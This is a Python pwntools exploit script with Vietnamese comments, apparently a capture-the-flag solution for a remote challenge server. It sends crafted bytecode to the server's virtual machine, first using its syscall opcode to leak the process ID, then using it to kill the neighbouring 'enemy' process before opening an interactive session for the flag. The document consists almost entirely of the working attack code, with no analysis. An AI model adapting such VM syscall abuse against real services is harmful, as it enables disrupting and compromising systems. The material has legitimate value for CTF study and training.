from pwn import *
import struct

# Kết nối đến server của giải (hoặc test local)
r = remote('marauder.ctf.ritsec.club', 1112)
# r = process('./arsenal')

# ==========================================
# GIAI ĐOẠN 1: Leak PID của server
# ==========================================
# Số lượng constants: 0
payload1 = struct.pack('<I', 0)
# Bytecode: OP_SVC getpid (0x02 0x00)
payload1 += b'\x02\x00'
# Bytecode: OP_RETURN (0x01)
payload1 += b'\x01'

r.send(payload1)

# Server sẽ in ra các trace debug, ví dụ: 
# "0000 OP_SVC           getpid"
# "0002 OP_RETURN"
# "<giá trị PID>"
r.recvuntil(b'OP_RETURN\n')
pid_str = r.recvline().strip()
print(f"[+] Leaked PID string: {pid_str.decode()}")

pid = int(float(pid_str))
target_pid = pid - 1

print(f"[+] Our PID: {pid}")
print(f"[+] Target Enemy PID: {target_pid}")

# ==========================================
# GIAI ĐOẠN 2: Tiêu diệt Enemy PID
# ==========================================
# Số lượng constants: 2 (target_pid và giá trị dummy 0.0)
payload2 = struct.pack('<I', 2)
payload2 += struct.pack('<d', float(target_pid)) # constants[0]
payload2 += struct.pack('<d', 0.0)               # constants[1] (dummy)

# Bytecode: OP_CONSTANT 0 (push target_pid vào stack)
payload2 += b'\x00\x00'
# Bytecode: OP_SVC kill (pop target_pid ra và kill)
payload2 += b'\x02\x01'
# Bytecode: OP_CONSTANT 1 (push 0.0 vào làm dummy)
payload2 += b'\x00\x01'
# Bytecode: OP_RETURN (pop giá trị dummy để tránh lỗi stack underflow, rồi return)
payload2 += b'\x01'

r.send(payload2)

# Lấy flag
r.interactive()